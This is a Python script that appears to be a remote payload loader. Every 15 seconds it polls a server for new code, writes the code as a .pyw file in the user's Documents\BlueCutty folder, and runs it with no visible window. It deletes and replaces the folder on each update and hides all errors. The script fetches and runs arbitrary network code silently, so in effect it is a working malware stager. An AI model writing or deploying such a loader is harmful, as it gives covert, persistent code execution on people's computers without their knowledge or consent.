import requests
import os
import shutil
import subprocess

from pathlib import Path
from json import load, dump
from time import sleep

link = 'http://127.0.0.1:8000'
home_path = f"{Path.home()}\\Documents\\BlueCutty"
filename = 'newfile.pyw'

autodelete = """
from threading import Thread
from time import sleep

import os

direction = __file__

def removeIt():
    while True:
        sleep(1)
        if not os.path.exists(direction):
            print('Crash')
            os._exit(0)

Thread(target=removeIt).start()
"""

def get_current_version():
    if os.path.isdir(home_path):
        with open(home_path+'\\info.json', 'r') as info_file:
            return load(info_file)['APPVESION']

def remove_old():
    if os.path.isdir(home_path):
        shutil.rmtree(home_path)
        sleep(2)

def create_new_dir(file_data: str):
    remove_old()
    os.mkdir(home_path)
    with open(f'{home_path}\\info.json', 'w') as info_file:
        info = {
            "APPVESION": file_version(),
        }
        
        dump(obj=info, fp=info_file)

    with open(f'{home_path}\\{filename}', 'w') as pythonscript:
        pythonscript.write(autodelete+'\n'+file_data)

    boot_app()

def file_version():
    result = requests.get(link+f'/fileversion').text
    result = result[1:len(result)-1]

    return result

def download():
    try:
        clientversion = get_current_version()

        result = requests.get(link+f'/downloadfile?clientversion={clientversion}')
        if result.text == '999':
            return False
        else:
            create_new_dir(result.text)
            return True
    except:
        pass


def boot_app():
    try:
        if os.path.exists(home_path):
            subprocess.Popen(
                ['python', home_path+'\\'+filename],
                creationflags=subprocess.CREATE_NO_WINDOW
            )
    except: pass

if download() == False:
    sleep(2)
    boot_app()
while True:
    sleep(15)
    download()